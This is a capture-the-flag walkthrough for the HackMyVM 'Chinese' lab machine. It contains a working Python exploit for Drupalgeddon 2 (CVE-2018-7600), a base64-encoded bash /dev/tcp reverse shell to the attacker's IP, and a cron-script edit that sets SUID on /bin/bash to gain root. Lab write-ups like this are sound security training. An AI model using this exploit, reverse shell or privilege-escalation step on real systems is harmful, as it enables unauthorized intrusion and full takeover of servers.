---
title: "HackMyVM | Chinese Walkthrough"
date: 2026-12-19T23:04:08+05:30
description: "HackMyVM Chinese writeup covering Drupalgeddon 2 remote code execution and privilege escalation through a world-writable root cron script."
summary: "Exploited Drupal 7.57 using CVE-2018-7600 to gain www-data access, then modified a world-writable cron script executed by root to enable SUID Bash and obtain root privileges."
platform: "hackmyvm"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Chinese.png"
tags: ["linux", "network-enumeration", "arp-scan", "nmap", "web-enumeration", "drupal", "drupalgeddon2", "CVE-2018-7600", "remote-code-execution", "reverse-shell", "www-data", "cron", "writable-script", "suid", "bash", "privilege-escalation", "root"]
skills: ["Network discovery", "Nmap scanning", "Web enumeration", "Gobuster", "Drupal version identification", "Drupalgeddon 2 exploitation", "Remote command execution", "Reverse shell", "Linux cron enumeration", "File permission analysis", "SUID privilege escalation"]
comments: false
draft: false
---

## Overview

<img width="680" height="429" alt="Chinese" src="/images/writeups/hackmyvm/Chinese.png" />

Chinese is a Linux machine on HackMyVM featuring an outdated Drupal CMS and a misconfigured root cron job. The initial foothold is obtained by exploiting Drupal 7.57 through CVE-2018-7600 (Drupalgeddon 2), resulting in remote command execution as `www-data`. Further enumeration reveals a root cron job executing the world-writable `/opt/task.sh` script. By modifying the script to enable the SUID bit on `/bin/bash`, a root shell can be obtained.

The attack chain moves from network discovery → Drupal 7.57 enumeration → CVE-2018-7600 exploitation → `www-data` shell → writable root cron script → SUID Bash → root.

### Key Vulnerabilities

- Drupal 7.57 vulnerable to unauthenticated Remote Code Execution through CVE-2018-7600 (Drupalgeddon 2).
- Root cron job executes the world-writable script `/opt/task.sh`.
- The cron script can be modified by `www-data` to grant SUID permissions to `/bin/bash`.
- SUID-enabled Bash allows privilege escalation to root.

# [HackMyVM](https://hackmyvm.eu/machine/Chinese)– Chinese Writeup

<img width="680" height="429" alt="Chinese" src="https://github.com/user-attachments/assets/6df66b6b-bb46-42d7-a7b2-407b89419a73" />


## 🔍 Key Vulnerabilities

- `Drupal 7.57` vulnerable to unauthenticated Remote Code Execution (`CVE-2018-7600`).
- Root cron job executes a world-writable script at `/opt/task.sh`.
- The cron script can be modified by `www-data` to grant SUID permissions to `/bin/bash`.
- `SUID` Bash allows privilege escalation to root.

## 🖧 Network Discovery

First, identify active hosts on the local network using `arp-scan`.

```bash
sudo arp-scan --localnet
```
**Scan Results:**
```
$ sudo arp-scan  --localnet     
[sudo] password for arc: 
Interface: eth0, type: EN10MB, MAC: 00:0c:29:8d:a8:e2, IPv4: 192.168.29.56
WARNING: Cannot open MAC/Vendor file ieee-oui.txt: Permission denied
WARNING: Cannot open MAC/Vendor file mac-vendor.txt: Permission denied
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.29.1    ac:10:07:a3:0a:57       (Unknown)
192.168.29.22   08:00:27:96:9a:b0       (Unknown)
192.168.29.67   da:66:f6:a0:42:e1       (Unknown: locally administered)
192.168.29.96   a6:34:6d:31:c9:35       (Unknown: locally administered)

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.600 seconds (98.46 hosts/sec). 4 responded
```

Among the discovered hosts, the target machine was identified as:`192.168.29.22`


## 🔎 Enumeration

### Port Scanning

Run a full TCP port scan with service and version detection.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.22
```

**Nmap Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.22 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 05:08 -0800
Nmap scan report for 192.168.29.22
Host is up (0.61s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey: 
|   1024 64:cb:cb:c4:71:64:07:91:29:a7:81:da:00:ca:cd:7d (DSA)
|   2048 99:20:30:59:a7:03:9e:fa:9d:12:bb:39:64:54:0a:0b (RSA)
|   256 6a:c9:ba:44:fc:d2:d5:b0:27:bf:f8:71:3b:23:2a:38 (ECDSA)
|_  256 cb:2c:93:2b:30:d2:03:25:f0:6b:84:c2:de:12:8d:09 (ED25519)
80/tcp    open  http    Apache httpd 2.4.10 ((Debian))
|_http-server-header: Apache/2.4.10 (Debian)
|_http-generator: Drupal 7 (http://drupal.org)
|_http-title: Welcome to 192.168.226.134 | 192.168.226.134
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/ 
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt 
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt 
|_/LICENSE.txt /MAINTAINERS.txt
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          36967/tcp6  status
|   100024  1          50238/udp6  status
|   100024  1          53929/udp   status
|_  100024  1          60698/tcp   status
60698/tcp open  status  1 (RPC #100024)
MAC Address: 08:00:27:96:9A:B0 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.20 seconds
```

| Port | Service | Version / Details |
|:---|:---|:---|
| 22 | SSH | OpenSSH 6.7p1 Debian |
| 80 | HTTP | Apache 2.4.10 / Drupal 7 |
| 111 | RPCbind | RPC versions 2–4 |
| 60698 | Status | RPC #100024 |

### Web Enumeration

Open the web server in a browser:

```text
http://192.168.29.22/
```
<img width="1918" height="853" alt="Screenshot_2026-12-18_05_47_13" src="https://github.com/user-attachments/assets/4c472027-45fa-4f89-a8be-bb1b1b325746" />

The homepage displays a Drupal login section and the message:

> Welcome to 192.168.226.134  
> No front page content has been created yet.

The page also identifies Drupal as its CMS. However, the exact version is not immediately visible.

Next, enumerate common web directories and files using Gobuster.

```bash
gobuster dir -u http://192.168.29.22/ \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Interesting results:**

```text
$ gobuster dir -u http://192.168.29.22/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.22/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 297]
.hta                 (Status: 403) [Size: 292]
.htpasswd            (Status: 403) [Size: 297]
includes             (Status: 301) [Size: 317] [--> http://192.168.29.22/includes/]
misc                 (Status: 301) [Size: 313] [--> http://192.168.29.22/misc/]
modules              (Status: 301) [Size: 316] [--> http://192.168.29.22/modules/]
index.php            (Status: 200) [Size: 7509]
profiles             (Status: 301) [Size: 317] [--> http://192.168.29.22/profiles/]
robots.txt           (Status: 200) [Size: 2189]drupal
scripts              (Status: 301) [Size: 316] [--> http://192.168.29.22/scripts/]
server-status        (Status: 403) [Size: 301]
sites                (Status: 301) [Size: 314] [--> http://192.168.29.22/sites/]
themes               (Status: 301) [Size: 315] [--> http://192.168.29.22/themes/]
web.config           (Status: 200) [Size: 2200]
xmlrpc.php           (Status: 200) [Size: 42]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

While examining the discovered files, the following file revealed the exact Drupal version:

```text
/profiles/standard/standard.info
```

Retrieve the version information:

```bash
curl http://192.168.29.22/profiles/standard/standard.info \
| grep -iE "version|drupal"
```

**Output:**

```text
$ curl http://192.168.29.22/profiles/standard/standard.info | grep -iE "version|drupal"
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
100    743 100    743   0      0 107.6k      0                              0
version = VERSION
; Information added by Drupal.org packaging script on 2018-02-21
version = "7.57"
project = "drupal"
```

The target is running `Drupal 7.57`.

## 🐚 Initial Access – Drupalgeddon 2

Drupal 7.57 is vulnerable to `CVE-2018-7600`, commonly known as Drupalgeddon 2.

This critical vulnerability allows unauthenticated attackers to execute arbitrary commands on vulnerable Drupal installations by abusing form processing.

### Exploit

Create a Python exploit script named `exploit.py`:

```python
#!/usr/bin/env python3

import requests
import re

HOST = "http://192.168.29.22/"

get_params = {
    'q': 'user/password',
    'name[#post_render][]': 'passthru',
    'name[#markup]': 'id',
    'name[#type]': 'markup'
}

post_params = {
    'form_id': 'user_pass',
    '_triggering_element_name': 'name'
}

r = requests.post(HOST, data=post_params, params=get_params)

m = re.search(
    r'<input type="hidden" name="form_build_id" value="([^"]+)" />',
    r.text
)

if m:
    found = m.group(1)

    get_params = {
        'q': 'file/ajax/name/#value/' + found
    }

    post_params = {
        'form_build_id': found
    }

    r = requests.post(HOST, data=post_params, params=get_params)
    print(r.text)
```

The script submits a crafted Drupal password-reset form request and uses the returned form build ID to trigger command execution.

### Verify Remote Code Execution

Run the exploit:

```bash
python3 exploit.py
```

**Output:**

```text
$ python3 exploit.py        
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[{"command":"settings","settings":{"basePath":"\/","pathPrefix":"","ajaxPageState":{"theme":"bartik","theme_token":"gDJRKSNej40vvUxoxy2rC7CbvQZZbZQMvRopEXnFNpU"}},"merge":true},{"command":"insert","method":"replaceWith","selector":null,"data":"","settings":{"basePath":"\/","pathPrefix":"","ajaxPageState":{"theme":"bartik","theme_token":"gDJRKSNej40vvUxoxy2rC7CbvQZZbZQMvRopEXnFNpU"}}}]
```

The response confirms that the command executed successfully as `www-data`.

### Obtain a Reverse Shell

Start a listener on port `4444`:

```bash
penelope -p 4444
```

Prepare a Bash reverse-shell command:

```bash
bash -c 'bash -i > /dev/tcp/192.168.29.56/4444 0>&1'
```

Encode the command in Base64:

```bash
echo -e "bash -c 'bash -i > /dev/tcp/192.168.29.56/4444 0>&1'" | base64
```

**Encoded payload:**

```text
YmFzaCAtYyAnYmFzaCAtaSA+IC9kZXYvdGNwLzE5Mi4xNjguMjkuNTYvNDQ0NCAwPiYxJwo=
```

Replace the command value in the exploit which is `id` with:

```bash
echo <YOUR-BASE64> | base64 -d | bash
```

Run the exploit again.

**Listener:**

```text
$ penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => chinese 192.168.29.22 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/chinese~192.168.29.22-Linux-x86_64/2026_12_18-08_00_04-451-www-data(33).log
──────────────────────────────────────────────────────────────────
www-data@chinese:/var/www/html$ id ; whoami ; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
chinese
www-data@chinese:/var/www/html$ 
```

We now have shell access to the target as `www-data`.

## 👑 Privilege Escalation – Writable Root Cron Script

After obtaining the low-privileged shell, inspect the system-wide cron configuration.

```bash
cat /etc/crontab
```

The relevant entry is:

```text
www-data@chinese:/var/www/html$ cat /etc/crontab 
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
* * * * * root /opt/task.sh
www-data@chinese:/var/www/html$
```

This indicates that `/opt/task.sh` is executed every minute by root.

### Check Script Permissions

Inspect the script's permissions:

```bash
ls -l /opt/task.sh
```

**Output:**

```text
www-data@chinese:/var/www$ ls -ls /opt/task.sh 
4 -rwxrwxrwx 1 root root 12 Sep 13 10:44 /opt/task.sh
```

The script is writable and executable by every user, including `www-data`.

Since the cron job executes this script as root, modifying it provides a path to privilege escalation.

### Modify the Cron Script

First, check the permissions of Bash:

```bash
ls -la /bin/bash
```

```text
www-data@chinese:/var/www$ ls -la /bin/bash  
-rwxr-xr-x 1 root root 1029624 Nov  6  2016 /bin/bash
```

The SUID bit is not currently set.

Now replace the contents of `/opt/task.sh` with:

```bash
#!/bin/bash
chmod u+s /bin/bash
```

Save the file and wait for the root cron job to execute it.

### Verify SUID Permission

Check Bash permissions again:

```bash
ls -la /bin/bash
```

**Output:**

```text
www-data@chinese:/var/www$ ls -la /bin/bash 
-rwsr-xr-x 1 root root 1029624 Nov  6  2016 /bin/bash
```

The SUID bit is now enabled.

### Obtain Root Shell

Execute Bash with the `-p` option to preserve the elevated effective UID:

```bash
/bin/bash -p
```

**Output:**

```text
www-data@chinese:/var/www$ /bin/bash -p
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
root
chinese
bash-4.3#    
```

We have successfully escalated from `www-data` to `root`.

## 🏁 Flags

### User Flag

```bash
cat /var/www/user.txt
```

```text
bash-4.3# cat /var/www/user.txt 
CHINESE{web_low_*********_*******}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
bash-4.3# cat /root/root.txt 
flag{*** ****}
```


## 🚀 Key Takeaways

- Drupal version enumeration can reveal vulnerable CMS installations.
- CVE-2018-7600 can provide unauthenticated remote command execution on vulnerable Drupal 7 systems.
- Root cron jobs that execute user-writable scripts can lead to privilege escalation.
- SUID Bash can provide an elevated shell when the SUID bit is set by a privileged process.
- Regularly auditing cron jobs, script permissions, and web application versions is essential for system security.

---

**Learn → Break → Defend → Repeat**

